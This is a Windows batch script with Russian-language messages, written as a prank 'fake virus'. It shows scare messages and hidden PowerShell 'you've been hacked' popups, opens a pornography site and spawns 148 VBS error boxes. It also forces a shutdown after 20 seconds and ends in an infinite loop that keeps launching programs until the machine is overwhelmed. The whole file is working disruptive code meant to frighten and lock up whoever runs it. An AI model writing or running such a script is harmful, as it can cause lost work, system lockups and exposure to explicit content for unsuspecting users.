@echo off
chcp 65001 >nul
color 0c
title !!! ТВОЙ КОМП ПОД АТАКОЙ !!!

echo Запуск вируса...
ping localhost -n 2 >nul
start notepad
start calc
start mspaint
echo Удаление файлов Windows началось...
ping localhost -n 2 >nul
echo Ошибка! Система повреждена!
ping localhost -n 2 >nul

:: Скример
powershell -windowstyle hidden -command "Add-Type -AssemblyName PresentationFramework;[System.Windows.MessageBox]::Show('БУУУ! ТЕБЯ ВЗЛОМАЛИ!', 'Ошибка', 'OK', 'Error')"

:: Открыть браузер с "контентом"
start https://www.pornhub.com

echo echo Вы точно хотите удалить Windows? > delete.bat
echo pause >> delete.bat
start delete.bat

@echo off
setlocal EnableDelayedExpansion
for /L %%i in (1,1,148) do (
    echo msgbox "БУУУУ! ХАНА КОМПУ! %%i", 16, "Ошибка №%%i" > %temp%\error%%i.vbs
    start %temp%\error%%i.vbs
)

:: Скример
powershell -windowstyle hidden -command "Add-Type -AssemblyName PresentationFramework;[System.Windows.MessageBox]::Show('БУУУ! ТЕБЯ ВЗЛОМАЛИ!', 'Ошибка', 'OK', 'Error')"

:: Выключение через 20 сек
shutdown -s -t 20 -c "Ты проиграл... Windows уходит на покой :)"

@echo off
:loop
start notepad
start calc
start mspaint
goto loop